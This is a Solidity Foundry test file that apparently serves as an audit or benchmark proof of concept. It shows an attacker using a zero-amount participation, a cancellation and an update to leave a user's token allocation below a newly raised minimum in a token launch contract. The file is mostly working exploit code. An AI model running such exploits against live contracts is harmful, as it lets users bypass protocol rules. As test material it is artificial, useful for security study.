// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_128_L06b1_r2 is ExhibitHarness {
    bytes32 private constant GROUP_ID = keccak256("L04_GROUP");
    bytes32 private constant USER_ID = keccak256("L04_USER");
    bytes32 private constant ZERO_ID = keccak256("L04_ZERO");
    bytes32 private constant MAIN_ID = keccak256("L04_MAIN");
    bytes32 private constant NEW_ID = keccak256("L04_NEW");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));

        vm.prank(admin.addr);
        currency.transfer(attacker, 2000e18);

        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);

        _createGroup();
        _participate(attacker, ZERO_ID, 0);
        _participate(attacker, MAIN_ID, 1000e18);
        _setMin(500e18);
        _cancel(attacker, MAIN_ID);
        _update(attacker, ZERO_ID, NEW_ID, 400e18);

        uint256 userTokens = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        assertEq(userTokens, 400e18, "sub-min update should have been rejected");
        assertLt(userTokens, 500e18, "user tokens below min");
        _impact("broken_invariant", 1);
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _setMin(uint256 newMin) private {
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        settings.minTokenAmountPerUser = newMin;
        vm.prank(manager);
        launch.setLaunchGroupSettings(GROUP_ID, settings);
    }

    function _participate(address user, bytes32 partId, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.participate(req, sig);
    }

    function _cancel(address user, bytes32 partId) private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.cancelParticipation(req, sig);
    }

    function _update(address user, bytes32 prevId, bytes32 newId, uint256 amount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.updateParticipation(req, sig);
    }
}
